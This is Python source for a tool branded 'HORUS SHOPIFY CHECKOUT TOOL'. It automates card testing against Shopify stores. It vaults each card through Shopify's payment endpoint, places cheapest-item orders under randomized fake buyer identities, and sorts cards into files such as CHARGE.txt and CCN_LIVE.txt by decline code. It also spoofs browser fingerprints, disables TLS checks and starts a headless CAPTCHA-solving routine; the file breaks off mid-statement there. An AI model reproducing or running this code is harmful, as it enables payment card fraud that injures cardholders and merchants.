# -*- coding: utf-8 -*-
# ╔══════════════════════════════════════════════════════╗
# ║   HORUS SHOPIFY CHECKOUT TOOL  v3.0                  ║
# ║   curl_cffi + selenium + requests                    ║
# ║   For Horus terminal (Python 3.14)                   ║
# ╚══════════════════════════════════════════════════════╝
import uuid
import random
import json
import time
import re
import os
import sys
import html as _html
from datetime import datetime
from urllib.parse import urlparse

# ─── HTTP client: curl_cffi (preferred) or requests ───
try:
    from curl_cffi import requests as _curl_requests
    _CURL_OK = True
except ImportError:
    _curl_requests = None
    _CURL_OK = False
    import requests as _requests

# ─── Selenium (for CAPTCHA / terms checkbox) ───
try:
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options as ChromeOptions
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    _SELENIUM_OK = True
except ImportError:
    _SELENIUM_OK = False

_UA_POOL = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
]
_CH_UA_POOL = [
    '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"',
    '"Not?A_Brand";v="99", "Google Chrome";v="133", "Chromium";v="133"',
    '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
]
_CH_UA_PLATFORM_POOL = ['"Windows"', '"macOS"', '"Linux"']

def _rand_ua():       return random.choice(_UA_POOL)
def _rand_ch_ua():    return random.choice(_CH_UA_POOL)
def _rand_platform(): return random.choice(_CH_UA_PLATFORM_POOL)


BANNER = r"""
╔══════════════════════════════════════════════════════════════════╗
║       HORUS SHOPIFY CHECKOUT TOOL  v3.0                          ║
║ ⚡ curl_cffi | 🤖 selenium | 👑 @CyberCoderBD                     ║
║         👨‍💻 Developer  :  @CyberCoderBD                          ║
║         📢 Channel     :  @CyberCoderBD                          ║
╚══════════════════════════════════════════════════════════════════╝
"""

GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
CYAN   = "\033[96m"
WHITE  = "\033[97m"
BOLD   = "\033[1m"
DIM    = "\033[2m"
RESET  = "\033[0m"

RESULT_FILES = {
    "CHARGED":             "CHARGE.txt",
    "CCN_LIVE":            "CCN_LIVE.txt",
    "APPROVED":            "APPROVED.txt",
    "PENDING":             "PENDING.txt",
    "DECLINED":            "DECLINED.txt",
    "CAPTCHA":             "CAPTCHA.txt",
    "GATEWAY_UNAVAILABLE": "GATEWAY_UNAVAILABLE.txt",
    "ERROR":               "ERROR.txt",
}

CCN_LIVE_CODES = {
    "INSUFFICIENT_FUNDS", "INSUFFICIENT_FUND",
    "INVALID_CVC", "INCORRECT_CVC", "CVV_FAIL", "INVALID_CVV", "CVV_ERROR",
    "EXPIRED_CARD", "INVALID_EXPIRY",
    "PAYMENTS_CREDIT_CARD_BASE_INSUFFICIENT_FUNDS",
    "PAYMENTS_CREDIT_CARD_BASE_INVALID_CVC",
    "PAYMENTS_CREDIT_CARD_BASE_EXPIRED",
}
APPROVAL_CODES = {
    "PAYMENTS_CREDIT_CARD_BASE_INSUFFICIENT_FUNDS",
    "PAYMENTS_CREDIT_CARD_BASE_INVALID_CVC",
    "PAYMENTS_CREDIT_CARD_BASE_EXPIRED",
}
DECLINE_CODES = {
    "PAYMENTS_CREDIT_CARD_BASE_STOLEN_CARD",
    "PAYMENTS_CREDIT_CARD_BASE_LOST_CARD",
    "PAYMENTS_CREDIT_CARD_BASE_FRAUDULENT",
    "PAYMENTS_CREDIT_CARD_BASE_GENERIC_DECLINE",
    "PAYMENTS_CREDIT_CARD_BASE_DO_NOT_HONOR",
    "PAYMENTS_CREDIT_CARD_BASE_PICKUP_CARD",
    "PAYMENTS_CREDIT_CARD_BASE_INVALID_NUMBER",
    "PAYMENTS_CREDIT_CARD_BASE_INVALID_EXPIRY",
    "PAYMENTS_CREDIT_CARD_BASE_CALL_ISSUER",
    "GENERIC_ERROR",
}
SITE_SKIP_CODES = {
    "BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP",
    "PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE",
    "PAYMENTS_INVALID_GATEWAY_FOR_DEVELOPMENT_STORE",
    "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE",
    "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE",
    "REQUIRED_ARTIFACTS_UNAVAILABLE",
}

def classify_ccn_live(code):
    if not code:
        return None
    return "CCN_LIVE" if str(code).upper() in CCN_LIVE_CODES else None

_SUBMIT_QUERY = (
    "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],"
    "$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){"
    "submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields "
    "postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){"
    "...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitFailed{reason __typename}"
    "...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}"
    "...on Throttled{pollAfter pollUrl queueToken __typename}"
    "...on CheckpointDenied{redirectUrl __typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}"
    "fragment ReceiptDetails on Receipt{"
    "...on ProcessedReceipt{id token __typename}"
    "...on ProcessingReceipt{id pollDelay __typename}"
    "...on ActionRequiredReceipt{id __typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"
)

_POLL_QUERY = (
    "query PollForReceipt($receiptId:ID!,$sessionToken:String!){"
    "receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){"
    "...ReceiptDetails __typename}}"
    "fragment ReceiptDetails on Receipt{"
    "...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}"
    "...on ProcessingReceipt{id pollDelay __typename}"
    "...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}"
)


def color(text, c): return f"{c}{text}{RESET}"
def ok(msg):        print(color(f"  ✅  {msg}", GREEN))
def fail(msg):      print(color(f"  ❌  {msg}", RED))
def info(msg):      print(color(f"  ℹ️  {msg}", CYAN))
def warn(msg):      print(color(f"  ⚠️  {msg}", YELLOW))

def save_result(category, line):
    path = RESULT_FILES.get(category, "ERROR.txt")
    ts   = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(path, "a", encoding="utf-8") as f:
        f.write(f"[{ts}] [{category}] {line}\n")

def find_between(s, start, end):
    try:
        i = s.find(start)
        if i == -1: return ""
        i += len(start)
        j = s.find(end, i)
        return s[i:j] if j != -1 else ""
    except Exception:
        return ""


# ─── HTTP wrapper — curl_cffi or requests ───
class _Http:
    def __init__(self):
        self._curl = None
        self._req = None
        if _CURL_OK:
            try:
                self._curl = _curl_requests.Session(impersonate="chrome136")
                self._curl.verify = False
            except Exception:
                self._curl = None
        if self._curl is None:
            import requests as _r
            self._req = _r.Session()
            self._req.verify = False
        self._http = self._curl or self._req

    @property
    def cookies(self):
        return getattr(self._http, 'cookies', {})

    def get(self, url, **kw):
        kw.setdefault('timeout', 30)
        return self._http.get(url, **kw)

    def post(self, url, **kw):
        kw.setdefault('timeout', 30)
        return self._http.post(url, **kw)


class ShopifyChecker:
    def __init__(self, base_url="https://obliphica.com", save_debug=False):
        self.http      = _Http()
        self.session   = self.http
        self.base_url  = base_url.rstrip('/')
        _ua  = _rand_ua()
        _cua = _rand_ch_ua()
        _pf  = _rand_platform()
        self.headers   = {
            'accept':               '*/*',
            'accept-language':      'en-US,en;q=0.9',
            'priority':             'u=1, i',
            'sec-ch-ua':            _cua,
            'sec-ch-ua-mobile':     '?0',
            'sec-ch-ua-platform':   _pf,
            'sec-fetch-dest':       'empty',
            'sec-fetch-mode':       'cors',
            'sec-fetch-site':       'same-origin',
            'user-agent':           _ua
        }
        self.checkout_id               = None
        self.variant_id                = None
        self.product_id                = None
        self.product_title             = None
        self.product_price             = None
        self.checkout_url              = None
        self._checkout_html_from_start = None
        self.session_token             = None
        self.signature                 = None
        self.stable_id                 = None
        self.queue_token               = None
        self.client_id                 = None
        self.visit_token               = None
        self.shop_id                   = None
        self.cart_token                = None
        self.payment_method_identifier = None
        self.checkpoint_data           = None
        self.delivery_line_stable_id   = None
        self.requires_shipping         = True
        self.signed_handles            = []
        self.graphql_base              = None
        self.build_id                  = None
        self.pci_build_hash            = None
        self._last_responses           = []
        self._verbose                  = False
        self._save_debug               = save_debug
        self._checkout_html            = None
        self.gateway_id                = None
        self.gateway_name              = None

    def _track_response(self, text):
        self._last_responses.append(text)
        if len(self._last_responses) > 2:
            self._last_responses.pop(0)

    def _log(self, msg):
        if self._verbose:
            print(color(f"[*] {msg}", DIM))

    def get_random_address(self):
        first_names = ["James","Mary","Robert","Patricia","John","Jennifer","Michael","Linda","David","Susan"]
        last_names  = ["Smith","Jones","Taylor","Brown","Williams","Wilson","Johnson","Davies","Miller","Davis"]
        streets     = ["Maple St","Oak Ave","Washington Blvd","Lakeview Dr","Park Way","Broadway","Elm St","Pine Ave"]
        cities = [
            ("Ketchikan","AK","99901"), ("Los Angeles","CA","90001"),
            ("New York","NY","10001"),  ("Houston","TX","77001"),
            ("Miami","FL","33101"),     ("Chicago","IL","60601"),
            ("Phoenix","AZ","85001"),   ("Seattle","WA","98101"),
        ]
        fn = random.choice(first_names)
        ln = random.choice(last_names)
        street = f"{random.randint(100,9999)} {random.choice(streets)}"
        city, state, zp = random.choice(cities)
        return {
            "firstName": fn, "lastName": ln,
            "address1": street, "city": city,
            "zoneCode": state, "postalCode": zp,
            "countryCode": "US",
            "phone": f"+1703{random.randint(210,999)}{random.randint(1000,9999)}",
            "company": "".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5))
        }

    def get_initial_session(self):
        self._log("STEP 1 — Initializing session via /cart.js ...")
        try:
            r = self.session.get(f"{self.base_url}/cart.js", headers=self.headers)
            if r.status_code not in (200, 302):
                return False
        except Exception:
            return False
        cookies = self.session.cookies
        self.client_id   = cookies.get('_shopify_y') or cookies.get('shopify_client_id') or str(uuid.uuid4())
        self.visit_token = cookies.get('_shopify_s') or str(uuid.uuid4())
        try:
            cart_data = r.json() if r.status_code == 200 else {}
        except Exception:
            cart_data = {}
        self.cart_token = cart_data.get('token', '')
        return True

    def find_cheapest_product(self):
        self._log("STEP 3 — Finding cheapest available product ...")
        try:
            r = self.session.get(f"{self.base_url}/products.json", headers=self.headers)
            products = r.json().get('products', [])
            cheapest_variant = None
            cheapest_product = None
            min_price = float('inf')
            for p in products:
                for v in p['variants']:
                    if v.get('available'):
                        price = float(v['price'])
                        if price < min_price:
                            min_price = price
                            cheapest_variant = v
                            cheapest_product = p
                            self.product_id = p['id']
            if cheapest_variant:
                self.variant_id    = cheapest_variant['id']
                self.product_price = cheapest_variant.get('price')
                self.product_title = cheapest_product.get('title', '') if cheapest_product else ''
                return True
            return False
        except Exception:
            return False

    def add_to_cart(self):
        self._log("STEP 4 — Adding to cart ...")
        url = f"{self.base_url}/cart/add.js"
        headers = self.headers.copy()
        headers['content-type'] = 'application/x-www-form-urlencoded; charset=UTF-8'
        headers['accept'] = 'application/json, text/javascript, */*; q=0.01'
        headers['x-requested-with'] = 'XMLHttpRequest'
        headers['origin'] = self.base_url
        data = {'id': self.variant_id, 'quantity': 1, 'form_type': 'product', 'utf8': '✓'}
        r = self.session.post(url, data=data, headers=headers)
        if r.status_code == 200:
            j = r.json()
            self.cart_token = j.get('cart_token', self.cart_token)
            return True
        return False

    def start_checkout(self):
        self._log("STEP 9 — Starting checkout ...")
        url = f"{self.base_url}/cart"
        headers = self.headers.copy()
        headers['accept']                  = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
        headers['content-type']            = 'application/x-www-form-urlencoded'
        headers['cache-control']           = 'max-age=0'
        headers['origin']                  = self.base_url
        headers['referer']                 = f"{self.base_url}/cart"
        headers['priority']                = 'u=0, i'
        headers['sec-fetch-dest']          = 'document'
        headers['sec-fetch-mode']          = 'navigate'
        headers['sec-fetch-user']          = '?1'
        headers['upgrade-insecure-requests'] = '1'
        data = f'updates%5B%5D=1&checkout=&cart_token={self.cart_token or ""}'
        r = self.session.post(url, data=data, headers=headers)
        self.checkout_url = r.url
        self._checkout_html_from_start = r.text
        match = re.search(r'/checkouts/(?:cn/)?([a-zA-Z0-9]+)', self.checkout_url)
        if match:
            self.checkout_id = match.group(1)
            return True
        return False

    def get_checkout_metadata(self):
        self._log("STEP 10 — Extracting tokens from checkout page ...")
        headers = self.headers.copy()
        headers['accept']                  = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
        headers['sec-fetch-dest']          = 'document'
        headers['sec-fetch-mode']          = 'navigate'
        headers['sec-fetch-site']          = 'same-origin'
        headers['upgrade-insecure-requests'] = '1'
        headers['priority']                = 'u=0, i'

        html = getattr(self, '_checkout_html_from_start', '') or ''
        from_start = bool(html and 'paymentMethodIdentifier' in html)

        retries = 3
        while not from_start and retries > 0:
            self._log(f"identifier missing — retry POST /cart ({retries} left)")
            retries -= 1
            time.sleep(2.5)
            if self.start_checkout():
                html = getattr(self, '_checkout_html_from_start', '') or ''
                from_start = bool(html and 'paymentMethodIdentifier' in html)

        if not from_start:
            try:
                r = self.session.get(self.checkout_url, headers=headers)
                html = r.text
            except Exception:
                pass

        self._checkout_html = html
        decoded = _html.unescape(html)
        self._log(f"HTML source: {'POST /cart' if from_start else 'GET checkout_url'}")

        m = re.search(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', html)
        if m:
            self.session_token = m.group(1)
        if not self.session_token:
            pats = [
                r'"sessionToken"\s*:\s*"(AAEB[^"]+)"',
                r"'sessionToken'\s*:\s*'(AAEB[^']+)'",
                r'sessionToken[\s:=]+["\'"]?(AAEB[A-Za-z0-9_\-]+)',
                r'\"sessionToken\":\"(AAEB[^\"]+)',
                r'(AAEB[A-Za-z0-9_\-]{30,})',
            ]
            for pat in pats:
                m = re.search(pat, html)
                if m:
                    self.session_token = m.group(1)
                    break

        sig_patterns = [
            r'"shopifyPaymentRequestIdentificationSignature"\s*:\s*"(eyJ[^"]+)"',
            r'"identificationSignature"\s*:\s*"(eyJ[^"]+)"',
            r'"paymentsSignature"\s*:\s*"(eyJ[^"]+)"',
            r'"signature"\s*:\s*"(eyJ[^"]+)"',
            r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)',
        ]
        for pat in sig_patterns:
            m = re.search(pat, html)
            if m:
                self.signature = m.group(1)
                break

        stable_patterns = [
            r'"stableId"\s*:\s*"([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})"',
            r'stableId[\s:=]+["\'"]([0-9a-f-]{36})',
        ]
        for pat in stable_patterns:
            m = re.search(pat, html)
            if m:
                self.stable_id = m.group(1)
                break
        if not self.stable_id:
            self.stable_id = str(uuid.uuid4())

        self.queue_token = find_between(html, 'queueToken&quot;:&quot;', '&quot;') or None
        self.payment_method_identifier = find_between(html, 'paymentMethodIdentifier&quot;:&quot;', '&quot;') or None
        _checkpoint_token = find_between(html, 'checkpointToken&quot;:&quot;', '&quot;')
        if not _checkpoint_token:
            _checkpoint_token = find_between(html, 'captchaToken&quot;:&quot;', '&quot;')
        if not _checkpoint_token:
            _checkpoint_token = find_between(html, '"checkpointToken":"', '"')
        self.checkpoint_data = {"token": _checkpoint_token} if _checkpoint_token else None

        for start, end in [
            ('deliveryLineStableId&quot;:&quot;', '&quot;'),
            ('deliveryGroupStableId&quot;:&quot;', '&quot;'),
        ]:
            v = find_between(html, start, end)
            if v:
                self.delivery_line_stable_id = v
                break
        if not self.delivery_line_stable_id:
            for pat in [
                r'"deliveryLineStableId"\s*:\s*"([^"]+)"',
                r'"deliveryGroupStableId"\s*:\s*"([^"]+)"',
                r'deliveryLines&quot;:\[\{&quot;stableId&quot;:&quot;([^&]+)&quot;',
                r'"deliveryLines"\s*:\s*\[\s*\{\s*"stableId"\s*:\s*"([^"]+)"',
            ]:
                m = re.search(pat, html)
                if m:
                    self.delivery_line_stable_id = m.group(1)
                    break

        m = re.search(r'deliveryMethodTypes&quot;:\[&quot;([^&]+)&quot;', html)
        if m:
            self.requires_shipping = m.group(1) != 'NONE'
        elif 'requiresShipping&quot;:false' in html:
            self.requires_shipping = False
        else:
            self.requires_shipping = True

        self.gateway_id = find_between(html, 'gid://shopify/DirectPaymentGateway/', '&quot;')
        m = re.search(r'gid://shopify/DirectPaymentGateway/\d+&quot;,&quot;name&quot;:&quot;([^&]+)&quot;', html)
        if m:
            self.gateway_name = m.group(1)

        m = re.search(r'"shopId"\s*:\s*(\d+)', html)
        if not m:
            m = re.search(r'shop_id[\s:=]+(\d+)', html)
        self.shop_id = m.group(1) if m else "25603230"

        m = re.search(r'"buildId"\s*:\s*"([a-f0-9]{40})"', html)
        if not m:
            m = re.search(r'/build/([a-f0-9]{40})/', html)
        self.build_id = m.group(1) if m else '4663384ede457d59be87980de7797171b19f2a1b'

        pci_m = re.search(r'checkout\.pci\.shopifyinc\.com/build/([a-f0-9]+)/', html)
        self.pci_build_hash = pci_m.group(1) if pci_m else 'a8e4a94'

        signed_handles = re.findall(r'"signedHandle"\s*:\s*"([^"]+)"', html)
        if not signed_handles:
            raw = re.findall(r'\\"signedHandle\\":\"([^\\"]+)', html)
            signed_handles = [h.replace('\\n','').replace('\\r','') for h in raw]
        self.signed_handles = signed_handles

        print()
        print(color("  ─── Session Tokens ─────────────────────────────", CYAN))
        if self.session_token:
            ok(f"sessionToken            FOUND  ({self.session_token[:20]}...)")
        else:
            fail("sessionToken            MISSING")
        if self.signature:
            ok(f"signature               FOUND  ({self.signature[:20]}...)")
        else:
            warn("signature               MISSING")
        ok(f"stableId                {self.stable_id}")
        if self.queue_token:
            ok(f"queueToken              FOUND  ({self.queue_token[:20]}...)")
        else:
            warn("queueToken              MISSING")
        if self.payment_method_identifier:
            ok(f"paymentMethodIdentifier FOUND  ({self.payment_method_identifier})")
        else:
            fail("paymentMethodIdentifier MISSING  ← no direct card gateway on this shop")
        if self.checkpoint_data:
            ok(f"checkpointToken         FOUND  ({self.checkpoint_data['token'][:20]}...)")
        if self.delivery_line_stable_id:
            ok(f"deliveryLineStableId    {self.delivery_line_stable_id}")
        ok(f"requiresShipping        {self.requires_shipping}")
        if self.gateway_id:
            ok(f"gateway_id              {self.gateway_id}")
        if self.gateway_name:
            ok(f"gateway_name            {self.gateway_name}")
        if self.product_price:
            ok(f"product_price           ${self.product_price}")
        print(color("  ────────────────────────────────────────────────", CYAN))
        print()

        parsed = urlparse(self.checkout_url)
        if 'shopify.com' in parsed.netloc and 'checkout.' in parsed.netloc:
            self.graphql_base = f"{parsed.scheme}://{parsed.netloc}"
        else:
            self.graphql_base = self.base_url

        if self._save_debug:
            try:
                fname = f"debug_checkout_{self.checkout_id or 'x'}.html"
                with open(fname, "w", encoding="utf-8") as f:
                    f.write(html)
                warn(f"Checkout HTML saved → {fname}")
            except Exception:
                pass

        if not self.session_token:
            return False
        return True

    def vault_card(self, cc_details):
        parts = cc_details.strip().split('|')
        if len(parts) != 4:
            return None
        card_num, month, year, cvv = parts
        address = self.get_random_address()
        url     = "https://checkout.pci.shopifyinc.com/sessions"
        headers = {
            'accept':               'application/json',
            'accept-language':      'en-US,en;q=0.9',
            'content-type':         'application/json',
            'origin':               'https://checkout.pci.shopifyinc.com',
            'referer':              f'https://checkout.pci.shopifyinc.com/build/{self.pci_build_hash or "a8e4a94"}/number-ltr.html?identifier=&locationURL={self.checkout_url or ""}',
            'sec-ch-ua':            self.headers.get('sec-ch-ua', _rand_ch_ua()),
            'sec-ch-ua-mobile':     '?0',
            'sec-ch-ua-platform':   self.headers.get('sec-ch-ua-platform', _rand_platform()),
            'sec-fetch-dest':       'empty',
            'sec-fetch-mode':       'cors',
            'sec-fetch-site':       'same-origin',
            'sec-fetch-storage-access': 'none',
            'user-agent':           self.headers.get('user-agent', _rand_ua()),
            'priority':             'u=1, i'
        }
        if self.signature:
            headers['shopify-identification-signature'] = self.signature
        payload = {
            "credit_card": {
                "number":             card_num.strip(),
                "month":              int(month.strip()),
                "year":               int(year.strip()),
                "verification_value": cvv.strip(),
                "start_month":        None, "start_year": None,
                "issue_number":       "",
                "name":               f"{address['firstName']} {address['lastName']}"
            },
            "payment_session_scope": urlparse(self.base_url).netloc
        }
        try:
            r = self.session.post(url, json=payload, headers=headers)
        except Exception as e:
            self._log(f"vault_card exception: {e}")
            return None
        if r.status_code in (200, 201):
            vault_id = r.json().get('id')
            if vault_id:
                self._log(f"vault_id = {vault_id[:24]}...")
            return vault_id
        self._log(f"vault_card HTTP {r.status_code}: {r.text[:200]}")
        return None

    def _build_delivery_payload(self, address, destination_changed=True):
        stable_id = self.stable_id
        if not self.requires_shipping:
            line = {
                "selectedDeliveryStrategy": {
                    "deliveryStrategyMatchingConditions": {
                        "estimatedTimeInTransit": {"any": True},
                        "shipments": {"any": True},
                    },
                    "options": {},
                },
                "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                "deliveryMethodTypes": ["NONE"],
                "expectedTotalPrice": {"any": True},
                "destinationChanged": False,
            }
            if self.delivery_line_stable_id:
                line["stableId"] = self.delivery_line_stable_id
            return {
                "deliveryLines": [line],
                "noDeliveryRequired": [],
                "useProgressiveRates": False,
                "prefetchShippingRatesStrategy": None,
            }
        line = {
            "selectedDeliveryStrategy": {
                "deliveryStrategyMatchingConditions": {
                    "estimatedTimeInTransit": {"any": True},
                    "shipments": {"any": True},
                },
                "options": {},
            },
            "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
            "destination": {
                "streetAddress": {
                    "address1":    address['address1'],
                    "address2":    "",
                    "city":        address['city'],
                    "countryCode": address['countryCode'],
                    "postalCode":  address['postalCode'],
                    "company":     address.get('company',''),
                    "firstName":   address['firstName'],
                    "lastName":    address['lastName'],
                    "zoneCode":    address['zoneCode'],
                    "phone":       address['phone'],
                }
            },
            "deliveryMethodTypes": ["SHIPPING"],
            "expectedTotalPrice": {"any": True},
            "destinationChanged": destination_changed,
        }
        if self.delivery_line_stable_id:
            line["stableId"] = self.delivery_line_stable_id
        return {
            "deliveryLines": [line],
            "noDeliveryRequired": [],
            "useProgressiveRates": False,
            "prefetchShippingRatesStrategy": None,
        }

    def _make_graphql_headers(self):
        h = self.headers.copy()
        h['accept']                       = 'application/json'
        h['accept-language']              = 'en-US,en;q=0.9'
        h['content-type']                 = 'application/json'
        h['origin']                       = self.base_url
        h['priority']                     = 'u=1, i'
        h['referer']                      = self.checkout_url
        h['shopify-checkout-client']      = 'checkout-web/1.0'
        h['shopify-checkout-source']      = f'id="{self.checkout_id}", type="cn"'
        h['x-checkout-one-session-token'] = self.session_token
        h['x-checkout-web-deploy-stage']  = 'production'
        h['x-checkout-web-server-handling']   = 'fast'
        h['x-checkout-web-server-rendering']  = 'yes'
        h['x-checkout-web-source-id']     = self.checkout_id
        h['x-checkout-web-build-id']      = self.build_id or '4663384ede457d59be87980de7797171b19f2a1b'
        return h

    def _submit_payload(self, sessionid, address, destination_changed=False):
        buyer_email = f"{address['firstName'].lower()}{random.randint(10,99)}@gmail.com"
        return {
            "query": _SUBMIT_QUERY,
            "operationName": "SubmitForCompletion",
            "variables": {
                "attemptToken": f"{self.checkout_id}-{random.random()}",
                "metafields":   [],
                "analytics": {
                    "requestUrl": f"{self.base_url}/checkouts/cn/{self.checkout_id}",
                    "pageId":     str(uuid.uuid4()).upper()
                },
                "input": {
                    "checkpointData": self.checkpoint_data,
                    "sessionInput":   {"sessionToken": self.session_token},
                    "queueToken":     self.queue_token,
                    "discounts":      {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": self._build_delivery_payload(address, destination_changed),
                    "merchandise": {
                        "merchandiseLines": [{
                            "stableId": self.stable_id,
                            "quantity": {"items": {"value": 1}},
                            "expectedTotalPrice": {"any": True},
                            "merchandise": {
                                "productVariantReference": {
                                    "id": f"gid://shopify/ProductVariantMerchandise/{self.variant_id}",
                                    "variantId": f"gid://shopify/ProductVariant/{self.variant_id}",
                                    "properties": [],
                                    "sellingPlanId": None,
                                    "sellingPlanDigest": None
                                }
                            },
                            "lineComponentsSource": None,
                            "lineComponents": []
                        }]
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [{
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "paymentMethodIdentifier": self.payment_method_identifier,
                                    "sessionId": sessionid,
                                    "billingAddress": {
                                        "streetAddress": {
                                            "address1":    address['address1'],
                                            "address2":    "",
                                            "city":        address['city'],
                                            "countryCode": address['countryCode'],
                                            "postalCode":  address['postalCode'],
                                            "company":     address.get('company',''),
                                            "firstName":   address['firstName'],
                                            "lastName":    address['lastName'],
                                            "zoneCode":    address['zoneCode'],
                                            "phone":       address['phone']
                                        }
                                    },
                                },
                            },
                            "amount": {"any": True},
                            "dueAt": None,
                        }],
                        "billingAddress": {
                            "streetAddress": {
                                "address1":    address['address1'],
                                "address2":    "",
                                "city":        address['city'],
                                "countryCode": address['countryCode'],
                                "postalCode":  address['postalCode'],
                                "company":     address.get('company',''),
                                "firstName":   address['firstName'],
                                "lastName":    address['lastName'],
                                "zoneCode":    address['zoneCode'],
                                "phone":       address['phone']
                            }
                        }
                    },
                    "buyerIdentity": {
                        "buyerIdentity": {"presentmentCurrency": "USD", "countryCode": "US"},
                        "contactInfoV2": {"emailOrSms": {"value": buyer_email, "emailOrSmsChanged": False}},
                        "marketingConsent": [{"email": {"value": buyer_email}}],
                        "shopPayOptInPhone": {"countryCode": "US"}
                    },
                    "tip":     {"tipLines": []},
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {"any": True},
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions": []
                    },
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint": {
                        "signature": None, "signatureUuid": None,
                        "lineItemScriptChanges": [], "paymentScriptChanges": [], "shippingScriptChanges": []
                    },
                    "optionalDuties": {"buyerRefusesDuties": False}
                }
            }
        }

    def _poll_receipt(self, receipt_id, attempts=12, delay=0.6):
        if not receipt_id:
            return ("ERROR", receipt_id, {"msg": "no receipt id"})
        url = f"{self.graphql_base or self.base_url}/checkouts/unstable/graphql"
        headers = self._make_graphql_headers()
        last_tn = None
        for i in range(attempts):
            try:
                r = self.session.post(url, json={
                    "query": _POLL_QUERY,
                    "operationName": "PollForReceipt",
                    "variables": {"receiptId": receipt_id, "sessionToken": self.session_token}
                }, headers=headers)
            except Exception as e:
                self._log(f"poll exception: {e}")
                time.sleep(delay)
                continue
            if r.status_code != 200:
                self._log(f"poll HTTP {r.status_code}")
                time.sleep(delay)
                continue
            try:
                res = r.json()
            except Exception:
                time.sleep(delay)
                continue
            if 'errors' in res and res.get('data') is None:
                self._log(f"poll GraphQL errors: {res['errors']}")
                time.sleep(delay)
                continue
            rec = (res.get('data') or {}).get('receipt') or {}
            tn  = rec.get('__typename', '')
            last_tn = tn
            self._log(f"poll [{i+1}/{attempts}] {tn}")

            if tn == 'ProcessedReceipt' or rec.get('orderIdentity'):
                return ("CHARGED", receipt_id, rec)
            elif tn == 'FailedReceipt':
                err  = (rec.get('processingError') or {})
                code = err.get('code', 'UNKNOWN_FAIL')
                msg  = err.get('messageUntranslated', '')
                if code == 'CAPTCHA_REQUIRED' or 'CAPTCHA' in code.upper():
                    return ("CAPTCHA", receipt_id, {"code": code, "msg": msg})
                return ("DECLINED", receipt_id, {"code": code, "msg": msg})
            elif tn == 'ActionRequiredReceipt':
                return ("ACTION_REQUIRED", receipt_id, rec)
            elif tn == 'ProcessingReceipt':
                time.sleep(delay)
                continue
            else:
                time.sleep(delay)
                continue
        return ("PENDING", receipt_id, {"msg": f"poll timeout, last={last_tn}"})

    # ─────────────────────────────────────────────────────────────────
    # SELENIUM: solve CAPTCHA / terms checkbox
    # ─────────────────────────────────────────────────────────────────
    def _solve_with_selenium(self, checkout_url):
        if not _SELENIUM_OK:
            self._log("selenium not available")
            return False
        try:
            opts = ChromeOptions()
            opts.add_argument("--headless=new")
            opts.add_argument("--no-sandbox")
            opts.add_argument("--disable-dev-shm-usage")
            opts.add_argument("--disable-gpu")
            opts.add_argument("--window-size=1920,1080")
            opts.add_argument(f"--user-agent={self.headers.get('user-agent','')}")
            driver = webdriver.Chrome(options=opts)
            driver.get(checkout_url)

            try:
                WebDriverWait(driver, 15).until(
